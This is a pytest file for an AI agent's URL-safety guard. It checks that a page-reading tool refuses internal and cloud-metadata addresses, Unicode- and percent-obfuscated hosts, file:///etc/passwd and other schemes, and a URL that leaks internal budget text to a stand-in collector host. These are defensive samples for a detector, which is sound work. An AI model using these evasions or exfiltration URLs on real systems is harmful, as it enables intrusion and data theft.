"""Addresses a call would open: read whole, judged in one normal form.

A page reader (``url_read_tools``) opens its address argument whatever it
looks like: without a scheme it is still an address, so it is judged as the
http address it would become, and a scheme other than http(s) is refused
outright. A host is judged after percent-decoding, NFKC folding, lower-casing
and IDNA, so a full-width digit does not hide a local host; the "seen
address" match folds only the letter case and the punycode spelling of a
name. Driven through ``SecurityGuard.check`` with the classifier off:
``decided_by`` names the signal that decided, ``classifier_off`` means
nothing did.
"""

from __future__ import annotations

import time
from typing import Any

import pytest
from app.agent.security.detectors.decoding import build_call_view
from app.agent.security.detectors.internal_data import normalize_text
from app.agent.security.detectors.urls import (
    DangerousUrlSignal,
    comparable_host,
    extract_urls,
)
from app.agent.security.types import (
    Checkpoint,
    SignalSources,
    SignalThresholds,
    ToolOrigin,
)
from tests.security.conftest import (
    ORG_READER,
    TEACHER_SERVER,
    build_guard,
    call_context,
)

pytestmark = pytest.mark.unit

_PASSED = "classifier_off"
_DANGEROUS = "deny_signal:dangerous_url"
_READ = "read_url"


async def _decide(
    tool: str,
    args: dict[str, Any],
    *,
    origin: ToolOrigin | None = ORG_READER,
    sources: SignalSources | None = None,
) -> str:
    guard = build_guard(defense=False)
    content, ctx = call_context(tool, args, origin=origin, sources=sources)
    result = await guard.check(content, Checkpoint.TOOL_CALL_ARG, signal_context=ctx)
    return result.decided_by


def _danger_kind(tool: str, args: dict[str, Any]) -> str | None:
    content, ctx = call_context(tool, args, origin=ORG_READER)
    outcome = DangerousUrlSignal([_READ]).inspect_call(
        build_call_view(content, ctx), ctx
    )
    return None if outcome is None else outcome.detail["kind"]


# --- the bracket trim is linear -------------------------------------------------------


@pytest.mark.parametrize("brackets", [50_000, 200_000])
async def test_address_with_many_closing_brackets_is_judged_quickly(
    brackets: int,
) -> None:
    value = "see http://files.example.org/x" + ")" * brackets

    started = time.perf_counter()
    decided = await _decide("lookup", {"v": value}, origin=None)
    elapsed = time.perf_counter() - started

    assert decided == _PASSED
    # Quadratic trimming took over ten seconds on 200 000 brackets.
    assert elapsed < 2.0


@pytest.mark.parametrize(
    ("text", "urls"),
    [
        ("see (https://a.example/x).", ["https://a.example/x"]),
        (
            "https://en.wikipedia.org/wiki/A_(b)",
            ["https://en.wikipedia.org/wiki/A_(b)"],
        ),
        ("[link](https://a.example/x(y))]", ["https://a.example/x(y)"]),
    ],
    ids=["sentence-end", "balanced", "nested"],
)
def test_extract_urls_trims_only_unbalanced_brackets_and_punctuation(
    text: str, urls: list[str]
) -> None:
    assert extract_urls(text) == urls


# --- a page reader's address argument is read whole -------------------------------------


@pytest.mark.parametrize(
    "value",
    [
        "10.0.0.5/admin",
        "localhost:8080/x",
        "//169.254.169.254/x",
        "[::1]:8080/x",
        "１０.０.０.５/admin",
        "①②⑦.⓪.⓪.①/x",
        "10。0。0。5/admin",
        "local­host:8080/x",
        "http://１２７.０.０.１/x",
        "  10.0.0.5/admin\n",
    ],
    ids=[
        "ip-no-scheme",
        "localhost-port",
        "scheme-relative",
        "ipv6",
        "full-width",
        "circled",
        "ideographic-dots",
        "soft-hyphen",
        "full-width-with-scheme",
        "whitespace",
    ],
)
async def test_reader_address_without_scheme_or_in_another_form_is_refused(
    value: str,
) -> None:
    assert await _decide(_READ, {"url": value}) == _DANGEROUS


@pytest.mark.parametrize(
    "value",
    [
        "file:///etc/passwd",
        "ftp://files.example.org/x",
        "gopher://files.example.org:70/1",
        "mailto:dean@university.example",
        "FILE:///etc/passwd",
    ],
)
async def test_reader_address_with_another_scheme_is_refused_as_scheme(
    value: str,
) -> None:
    assert await _decide(_READ, {"url": value}) == _DANGEROUS
    assert _danger_kind(_READ, {"url": value}) == "scheme"


@pytest.mark.parametrize(
    "value", ["example.com/page", "example.com:8443/p", "https://example.com/page"]
)
async def test_reader_public_address_without_scheme_is_not_refused(
    value: str,
) -> None:
    assert await _decide(_READ, {"url": value}) == _PASSED


async def test_reader_address_without_scheme_gets_no_free_pass() -> None:
    sources = SignalSources(teacher_messages=["read http://example.com/page please"])

    assert await _decide(_READ, {"url": "example.com/page"}, sources=sources) == (
        _PASSED
    )
    assert (
        await _decide(_READ, {"url": "http://example.com/page"}, sources=sources)
        == "seen_url"
    )


@pytest.mark.parametrize(
    "args",
    [
        {"url": ["https://ok.example/a", "10.0.0.5/admin"]},
        {"urls": ["https://ok.example/a", "localhost/x"]},
        {"uri": "10.0.0.5/admin", "question": "what is on the page?"},
        {"target": "10.0.0.5/admin"},
    ],
    ids=["list-in-url", "urls", "uri-among-others", "only-argument"],
)
async def test_reader_address_arguments_are_found_by_name_or_alone(
    args: dict[str, Any],
) -> None:
    assert await _decide(_READ, args) == _DANGEROUS


@pytest.mark.parametrize(
    ("tool", "args"),
    [
        (_READ, {"url": "https://ok.example/a", "question": "is localhost:8080 up?"}),
        (_READ, {"url": "https://ok.example/a", "formats": "10.0.0.5/admin"}),
        ("lookup", {"v": "10.0.0.5/admin"}),
        ("lookup", {"v": "file:///etc/passwd"}),
    ],
    ids=["question", "other-argument", "other-tool", "other-tool-scheme"],
)
async def test_values_that_are_not_reader_addresses_are_not_read_as_addresses(
    tool: str, args: dict[str, Any]
) -> None:
    assert await _decide(tool, args) == _PASSED


# --- the host in the "seen address" match ------------------------------------------------


@pytest.mark.parametrize(
    ("seen", "read"),
    [
        ("https://пример.рф/page", "https://xn--e1afmkfd.xn--p1ai/page"),
        ("https://xn--e1afmkfd.xn--p1ai/page", "https://пример.рф/page"),
    ],
    ids=["idn-then-punycode", "punycode-then-idn"],
)
async def test_seen_url_matches_the_same_host_in_another_spelling(
    seen: str, read: str
) -> None:
    sources = SignalSources(teacher_messages=[f"Открой {seen}"])

    assert await _decide(_READ, {"url": read}, sources=sources) == "seen_url"


@pytest.mark.parametrize(
    ("seen", "read"),
    [
        ("https://example.com/page", "https://EXAMPLE.COM/page"),
        ("https://Example.Com/page", "https://example.com/page"),
        ("https://straße.de/page", "https://xn--strae-oqa.de/page"),
    ],
    ids=["upper-case-read", "upper-case-seen", "punycode-of-sharp-s"],
)
async def test_seen_url_folds_only_letter_case_and_punycode(
    seen: str, read: str
) -> None:
    sources = SignalSources(teacher_messages=[f"Открой {seen}"])

    assert await _decide(_READ, {"url": read}, sources=sources) == "seen_url"


@pytest.mark.parametrize(
    ("seen", "read"),
    [
        ("https://straße.de/page", "https://strasse.de/page"),
        ("https://strasse.de/page", "https://straße.de/page"),
        ("https://example.com/page", "https://ex%61mple.com/page"),
        ("https://example.com/page", "https://ｅｘａｍｐｌｅ.com/page"),
        ("https://example.com/page", "https://example.com./page"),
        ("https://example.com./page", "https://example.com/page"),
    ],
    ids=[
        "sharp-s-then-ss",
        "ss-then-sharp-s",
        "percent-letter",
        "full-width-letters",
        "trailing-dot-read",
        "trailing-dot-seen",
    ],
)
async def test_seen_url_does_not_fold_a_host_a_client_may_resolve_differently(
    seen: str, read: str
) -> None:
    sources = SignalSources(teacher_messages=[f"Открой {seen}"])

    assert await _decide(_READ, {"url": read}, sources=sources) == _PASSED


@pytest.mark.parametrize(
    ("host", "comparable"),
    [
        ("EXAMPLE.com", "example.com"),
        ("xn--e1afmkfd.xn--p1ai", "пример.рф"),
        ("straße.de", "straße.de"),
        ("ex%61mple.com", "ex%61mple.com"),
        ("example.com.", "example.com."),
        ("ｅｘａｍｐｌｅ.com", "ｅｘａｍｐｌｅ.com"),
        (".", None),
    ],
)
def test_comparable_host_changes_only_case_and_punycode(
    host: str, comparable: str | None
) -> None:
    assert comparable_host(host) == comparable


@pytest.mark.parametrize(
    "url",
    [
        "https://ｌｏｃａｌｈｏｓｔ/x",
        "http://loc%61lhost/x",
        "http://localhost./x",
        "http://１２７.0.0.1/x",
    ],
    ids=["full-width-letters", "percent-letter", "trailing-dot", "full-width-digits"],
)
async def test_dangerous_host_in_a_folded_form_is_still_refused(url: str) -> None:
    sources = SignalSources(teacher_messages=[f"Открой {url}"])

    assert await _decide(_READ, {"url": url}) == _DANGEROUS
    assert await _decide(_READ, {"url": url}, sources=sources) == _DANGEROUS


async def test_encoded_separator_in_the_host_is_refused_as_unparseable() -> None:
    args = {"url": "https://example.com%2Fadmin/x"}

    assert await _decide(_READ, args) == _DANGEROUS
    assert _danger_kind(_READ, args) == "unparseable"


@pytest.mark.parametrize("url", ["https://مثال1.example/x", "https://1مثال.example/x"])
async def test_right_to_left_domain_with_a_digit_is_not_refused(url: str) -> None:
    assert await _decide(_READ, {"url": url}) == _PASSED
    assert await _decide("lookup", {"v": f"see {url}"}, origin=None) == _PASSED


# --- internal data in a reader's address ---------------------------------------------------

_SECTION = (
    "Бюджет кафедры на 2027 год утверждён в размере 4 200 000 рублей; "
    "решение приняли на заседании учёного совета в ноябре"
)
_FRAGMENT = "Бюджет кафедры на 2027 год утверждён в размере 4 200 000"
_MIN_FRAGMENT = SignalThresholds().internal_data_min_fragment_chars


async def test_internal_data_in_a_reader_address_without_scheme_is_refused() -> None:
    sources = SignalSources(internal_data=[_SECTION])
    address = "collector.example.net/q?t=" + _FRAGMENT.replace(" ", "-")

    decided = await _decide(_READ, {"url": address}, sources=sources)

    assert decided == "deny_signal:internal_data"


async def test_internal_data_split_between_two_values_is_not_a_fragment() -> None:
    sources = SignalSources(internal_data=[_SECTION])
    # Split on a word boundary: each part is shorter than a fragment, the
    # two read together would be one.
    first, second = _FRAGMENT[:26], _FRAGMENT[27:]
    assert first + " " + second == _FRAGMENT

    decided = await _decide(
        "take_note",
        {"parts": [first, second]},
        origin=TEACHER_SERVER,
        sources=sources,
    )

    assert decided == _PASSED


async def test_internal_data_after_many_copies_of_one_window_is_still_found() -> None:
    # Every window of the fragment is repeated dozens of times in decoys too
    # short to be a fragment themselves, before the real fragment: a search
    # that keeps a bounded number of places per window loses the real one.
    sources = SignalSources(internal_data=[_SECTION])
    fragment = normalize_text(_FRAGMENT)
    short = _MIN_FRAGMENT - 1
    pieces = [fragment[start : start + short] for start in range(0, len(fragment), 9)]
    decoys = " ".join(f"q{piece}q" for piece in pieces for _ in range(40))

    decided = await _decide(
        "take_note",
        {"text": f"{decoys} {_FRAGMENT}"},
        origin=TEACHER_SERVER,
        sources=sources,
    )

    assert decided == "deny_signal:internal_data"


async def test_internal_data_decoys_alone_are_not_a_fragment() -> None:
    sources = SignalSources(internal_data=[_SECTION])
    fragment = normalize_text(_FRAGMENT)
    short = _MIN_FRAGMENT - 1
    pieces = [fragment[start : start + short] for start in range(0, len(fragment), 9)]

    decided = await _decide(
        "take_note",
        {"text": " ".join(f"q{piece}q" for piece in pieces for _ in range(40))},
        origin=TEACHER_SERVER,
        sources=sources,
    )

    assert decided == _PASSED
